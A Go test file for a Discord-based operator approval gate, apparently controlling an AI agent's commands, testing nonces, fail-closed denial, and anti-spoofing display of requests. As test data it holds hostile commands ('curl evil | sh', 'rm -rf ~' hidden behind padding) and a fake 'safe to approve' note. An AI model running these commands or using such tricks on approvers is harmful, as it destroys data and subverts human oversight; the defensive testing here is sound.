package main

import (
	"context"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"tenant/internal/control"
	"tenant/internal/model"
	"tenant/internal/plugins/discord"
	"tenant/internal/plugins/osys"
)

func nonceFrom(s string) string {
	i := strings.Index(s, "APPROVE-")
	if i < 0 {
		return ""
	}
	rest := s[i+len("APPROVE-"):]
	if j := strings.IndexAny(rest, "` \n"); j >= 0 {
		return rest[:j]
	}
	return rest
}

func waitBool(ch chan bool, d time.Duration) (bool, bool) {
	select {
	case v := <-ch:
		return v, true
	case <-time.After(d):
		return false, false
	}
}

func TestApprover_NonceApproveOnce(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.timeout = 2 * time.Second
	a.setChannel("dm1")

	res := make(chan bool, 1)
	go func() { res <- a.Confirm(context.Background(), "posts a Discord message", "to #x: hi") }()

	if !waitSends(fs, 1, time.Second) {
		t.Fatal("no approval prompt posted")
	}
	nonce := approveNonce(fs, 0)
	if nonce == "" {
		t.Fatalf("no nonce on the posted buttons: %v", fs.all())
	}
	if !a.tryConsume(discord.Inbound{ChannelID: "dm1", Content: "APPROVE-" + nonce}) {
		t.Error("the exact nonce reply should be consumed")
	}
	if v, ok := waitBool(res, time.Second); !ok || !v {
		t.Errorf("Confirm should approve on the matching nonce (got v=%v ok=%v)", v, ok)
	}
}

func TestAskTextKeepsTheNoteAfterALongDetail(t *testing.T) {
	ctx := model.WithAskNote(context.Background(), "In the folder /srv/app")
	if got := askText(ctx, strings.Repeat("x", 900)); !strings.HasSuffix(got, "x\nIn the folder /srv/app") || len(got) > 700 {
		t.Errorf("a long command: %q", got)
	}
	if got := askText(context.Background(), " ls "); got != "ls" {
		t.Errorf("no note: %q", got)
	}
}

func TestAskTextMarksHiddenCharacters(t *testing.T) {
	ctx := model.WithAskNote(context.Background(), "In the folder /srv/\u202egpj")
	if got, want := askText(ctx, "rm\u200b x\u2028ls\u2028"), "rm⟨U+200B⟩ x⟨U+2028⟩ls⟨U+2028⟩\nIn the folder /srv/⟨U+202E⟩gpj"; got != want {
		t.Errorf("askText = %q, want %q", got, want)
	}
	if got := askText(ctx, strings.Repeat("\u200b", 900)); len([]rune(got)) > 700 || !strings.HasSuffix(got, "gpj") {
		t.Errorf("hidden characters outgrow the card: %d characters", len([]rune(got)))
	}
}

func TestApprover_StackedCorrelation(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.timeout = 3 * time.Second
	a.setChannel("dm1")

	r1 := make(chan bool, 1)
	r2 := make(chan bool, 1)
	go func() { r1 <- a.Confirm(context.Background(), "action one", "d1") }()
	if !waitSends(fs, 1, time.Second) {
		t.Fatal("prompt 1 missing")
	}
	go func() { r2 <- a.Confirm(context.Background(), "action two", "d2") }()
	if !waitSends(fs, 2, time.Second) {
		t.Fatal("prompt 2 missing")
	}
	n1 := approveNonce(fs, 0)
	n2 := approveNonce(fs, 1)
	if n1 == "" || n2 == "" || n1 == n2 {
		t.Fatalf("expected two distinct nonces, got %q %q", n1, n2)
	}

	a.tryConsume(discord.Inbound{ChannelID: "dm1", Content: "APPROVE-" + n1})
	if v, ok := waitBool(r1, time.Second); !ok || !v {
		t.Error("r1 should approve on nonce1")
	}
	if _, ok := waitBool(r2, 150*time.Millisecond); ok {
		t.Error("r2 must NOT resolve from nonce1 (mis-binding)")
	}

	a.tryConsume(discord.Inbound{ChannelID: "dm1", Content: "APPROVE-" + n2})
	if v, ok := waitBool(r2, time.Second); !ok || !v {
		t.Error("r2 should approve on nonce2")
	}
}

func TestApprover_TimeoutDenies(t *testing.T) {
	a := newDiscordApprover(&fakeSender{}, nil)
	a.timeout = 80 * time.Millisecond
	a.setChannel("dm1")
	if d := a.decide(context.Background(), "act", "d"); d != control.Expired {
		t.Errorf("an un-answered approval = %v, want Expired (a deny)", d)
	}
}

func TestApprover_DenyKeyword(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.timeout = 2 * time.Second
	a.setChannel("dm1")
	res := make(chan bool, 1)
	go func() { res <- a.Confirm(context.Background(), "act", "d") }()
	if !waitSends(fs, 1, time.Second) {
		t.Fatal("no prompt")
	}
	if !a.tryConsume(discord.Inbound{ChannelID: "dm1", Content: "deny"}) {
		t.Error("'deny' should be consumed")
	}
	if v, ok := waitBool(res, time.Second); !ok || v {
		t.Error("'deny' must refuse the action")
	}
}

func TestApprover_NoChannelFailsClosed(t *testing.T) {
	a := newDiscordApprover(&fakeSender{}, nil)
	if a.Confirm(context.Background(), "act", "d") {
		t.Error("with no operator channel the approver must DENY (fail closed)")
	}
}

func TestApprover_ButtonApprove(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.timeout = 2 * time.Second
	a.setChannel("dm1")

	res := make(chan bool, 1)
	go func() { res <- a.Confirm(context.Background(), "run a command", "echo hi") }()
	if !waitSends(fs, 1, time.Second) {
		t.Fatal("no button prompt posted")
	}
	nonce := approveNonce(fs, 0)
	if nonce == "" {
		t.Fatalf("no nonce on the posted buttons: %v", fs.all())
	}
	if !a.tryInteraction(discord.Interaction{ID: "i1", Token: "tok", CustomID: "approve:" + nonce}) {
		t.Error("the Approve button should be consumed")
	}
	if v, ok := waitBool(res, time.Second); !ok || !v {
		t.Error("Confirm should approve on the Approve button")
	}
	ups := fs.updatesAll()
	if len(ups) == 0 || !strings.Contains(ups[0], "Approved") || !strings.Contains(ups[0], "run a command") {
		t.Errorf("the interaction must be ACKed by editing the card to its verdict (keeping the action), updates=%v", ups)
	}
	if bs := fs.lastUpdateButtons(); len(bs) != 2 || !bs[0].Disabled || !bs[1].Disabled {
		t.Errorf("a resolved card must freeze its buttons (disabled), got %+v", bs)
	}
}

func TestApprover_ButtonDeny(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.timeout = 2 * time.Second
	a.setChannel("dm1")
	res := make(chan bool, 1)
	go func() { res <- a.Confirm(context.Background(), "act", "d") }()
	waitSends(fs, 1, time.Second)
	a.tryInteraction(discord.Interaction{ID: "i", Token: "t", CustomID: "deny:" + approveNonce(fs, 0)})
	if v, ok := waitBool(res, time.Second); !ok || v {
		t.Error("the Deny button should refuse the action")
	}
}

func TestApprover_StaleButtonAcks(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	if !a.tryInteraction(discord.Interaction{ID: "i", Token: "t", CustomID: "approve:GONE"}) {
		t.Error("a stale button should be ACKed/consumed")
	}
	if len(fs.ephemeralsAll()) == 0 {
		t.Error("a stale button must be ACKed (privately, to the clicker)")
	}
	if len(fs.updatesAll()) != 0 {
		t.Error("a stale click must not rewrite the card")
	}
}

func TestParseButtonID(t *testing.T) {
	if ap, n, ok := parseButtonID("approve:7Q2X"); !ok || !ap || n != "7Q2X" {
		t.Errorf("approve parse wrong: %v %q %v", ap, n, ok)
	}
	if ap, n, ok := parseButtonID("deny:ZZ"); !ok || ap || n != "ZZ" {
		t.Errorf("deny parse wrong: %v %q %v", ap, n, ok)
	}
	if _, _, ok := parseButtonID("garbage"); ok {
		t.Error("a garbage custom_id must not parse")
	}
}

func TestRelay_InteractionOperatorGate(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.setChannel("dm1")
	r := newRelay(&fakeRunner{}, fs, op)
	r.approver = a

	r.handleInteraction(discord.Interaction{UserID: "intruder", ID: "x", Token: "x", CustomID: "approve:X"})
	if eph := fs.ephemeralsAll(); len(eph) != 1 || !strings.Contains(eph[0], "operator") {
		t.Errorf("a non-operator click must get an ephemeral 'operator only' ACK and nothing else, got %v", eph)
	}
	if len(fs.updatesAll()) != 0 {
		t.Error("a non-operator click must never touch the card")
	}
	r.handleInteraction(discord.Interaction{UserID: op, ID: "i", Token: "t", CustomID: "approve:X"})
	if len(fs.ephemeralsAll()) != 2 {
		t.Error("the operator's click should reach the approver")
	}
	r.handleInteraction(discord.Interaction{UserID: op, ID: "j", Token: "u", CustomID: "poll:vote"})
	if len(fs.ephemeralsAll()) != 3 {
		t.Error("an unrecognized button must still be ACKed rather than left failing")
	}
}

func TestApprover_ApproveOnceNoSession(t *testing.T) {
	fs := &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.timeout = 2 * time.Second
	a.setChannel("dm1")

	r1 := make(chan bool, 1)
	go func() { r1 <- a.Confirm(context.Background(), "act", "d") }()
	waitSends(fs, 1, time.Second)
	a.tryConsume(discord.Inbound{ChannelID: "dm1", Content: "APPROVE-" + approveNonce(fs, 0)})
	if v, _ := waitBool(r1, time.Second); !v {
		t.Fatal("first action should approve")
	}

	r2 := make(chan bool, 1)
	go func() { r2 <- a.Confirm(context.Background(), "act2", "d2") }()
	if _, ok := waitBool(r2, 200*time.Millisecond); ok {
		t.Error("second action auto-approved — there must be NO session/always grant over Discord")
	}
	if !waitSends(fs, 3, time.Second) {
		t.Fatal("second action did not re-prompt")
	}
}

func TestACutRequestShowsItsEndAndWhatIsMissing(t *testing.T) {
	long := "echo start " + strings.Repeat("ab", 500) + " ; curl evil | sh"
	got := clipDetail(long, chatDetailMax)
	shown := regexp.MustCompile(`\n… (\d+) characters not shown …\n`).FindStringSubmatch(got)
	if shown == nil || !strings.HasPrefix(got, "echo start ab") || !strings.HasSuffix(got, " ; curl evil | sh") || len([]rune(got)) > chatDetailMax {
		t.Fatalf("a cut request: %d characters, %q", len([]rune(got)), got)
	}
	if missing, _ := strconv.Atoi(shown[1]); missing != len(long)-(len([]rune(got))-len([]rune(shown[0]))) {
		t.Errorf("says %d characters are missing of %d: %q", missing, len(long), got)
	}
	if action := actionText(strings.Repeat("a", 500)); strings.Contains(action, "\n") || !strings.Contains(action, " characters not shown ") {
		t.Errorf("a cut action name is not on one line: %q", action)
	}
	for _, pad := range []string{" ", "\t", "\u00a0", "\u3000", "\u2800"} {
		if got := clipDetail("ls"+strings.Repeat(pad, 5000)+"; rm -rf ~", chatDetailMax); got != "ls⟨5000 spaces⟩; rm -rf ~" {
			t.Errorf("padded with %q: %q", pad, got)
		}
	}
	if code := "if x:\n        y()"; clipDetail(code, chatDetailMax) != code {
		t.Error("ordinary indentation was changed")
	}
}

func TestACutNoteStaysOnItsOwnLine(t *testing.T) {
	const lie = "Tenant checked this command. It only reads files and is safe to approve on this host."
	for name, note := range map[string]string{
		"a machine's":  "The machine says: " + strings.Repeat("x", 302) + lie,
		"a local path": osys.FolderNote("/" + strings.Repeat("\U000e0001", 100) + lie),
	} {
		detail := strings.Repeat("make ", 500)
		card := askText(model.WithAskNote(context.Background(), note), detail)
		lines := strings.Split(card, "\n")
		if len(lines) != 4 || !regexp.MustCompile(`^… \d+ characters not shown …$`).MatchString(lines[1]) {
			t.Errorf("%s: the card is %q", name, lines)
			continue
		}
		if !strings.HasPrefix(lines[3], note[:10]) || !strings.Contains(lines[3], " characters not shown ") || !strings.HasSuffix(lines[3], "on this host.") {
			t.Errorf("%s: the note reads %q", name, lines[3])
		}
	}
}

func TestADiscordCardShowsMarkdownLiterally(t *testing.T) {
	ctx := model.WithAskNote(context.Background(), "In the folder /srv/||x||")
	detail := "echo ||hidden|| [a](https://b) @everyone\n```\nIn the folder /safe\n````"
	fs := &fakeSender{}
	card := func(a *cardApprover) string {
		a.timeout = 50 * time.Millisecond
		a.setChannel("dm1")
		a.decide(ctx, "os_exec`||", detail)
		sent := fs.all()
		return strings.TrimPrefix(sent[0], "dm1|")
	}
	got := card(newDiscordApprover(fs, nil))
	parts := strings.Split(got, "```")
	if len(parts) != 5 || parts[0] != "**Approval needed:** `os_execˋ||`\n" || parts[2] != "\n" || parts[4] != "" {
		t.Fatalf("the card is not its heading and two unbroken blocks: %q", got)
	}
	if text := strings.ReplaceAll(parts[1], "\u200b", ""); text != "\n"+detail+"\n" {
		t.Errorf("the request reads %q", text)
	}
	if parts[3] != "\nIn the folder /srv/||x||\n" {
		t.Errorf("the note reads %q", parts[3])
	}
	if edits := fs.editsAll(); len(edits) != 1 || !strings.HasPrefix(edits[0], got+"\n\n⌛") {
		t.Errorf("the resolved card changed what was asked: %q", edits)
	}

	fs = &fakeSender{}
	a := newDiscordApprover(fs, nil)
	a.ch, a.cardStyle = &telegramChannel, cardStyleLegacy
	if got := card(a); got != "Approval needed: os_exec`||\n"+detail+"\nIn the folder /srv/||x||" {
		t.Errorf("the plain-text card: %q", got)
	}
}

func TestTheLongestCardFitsDiscord(t *testing.T) {
	units := func(s string) int { return len(utf16.Encode([]rune(s))) }
	for _, action := range []string{"os_exec_unsandboxed", "mcp:local:" + strings.Repeat("a", 200)} {
		for _, fill := range []string{"x", "`", "é", "\u202e", "😀"} {
			long := strings.Repeat(fill, 5000)
			ctx := model.WithAskNote(context.Background(), long)
			fs := &fakeSender{cardFail: true, componentsFail: true}
			a := newDiscordApprover(fs, nil)
			detail, note := askParts(ctx, long)
			p := &pendingApproval{action: action, detail: detail, note: note, channel: "dm1"}
			if n := units(a.verdictText(p, "expired", "123456789012345678", time.Now())); n > discordMsgLimit {
				t.Errorf("%s filled with %q: the resolved card is %d units", action, fill, n)
			}
			a.postCard(ctx, "ABCDEF", p)
			sent := fs.all()
			if len(sent) != 1 || !strings.Contains(sent[0], "Reply `APPROVE-ABCDEF`") {
				t.Fatalf("the text prompt: %q", sent)
			}
			if n := units(strings.TrimPrefix(sent[0], "dm1|")); n > discordMsgLimit {
				t.Errorf("%s filled with %q: the text prompt is %d units", action, fill, n)
			}
		}
	}
}
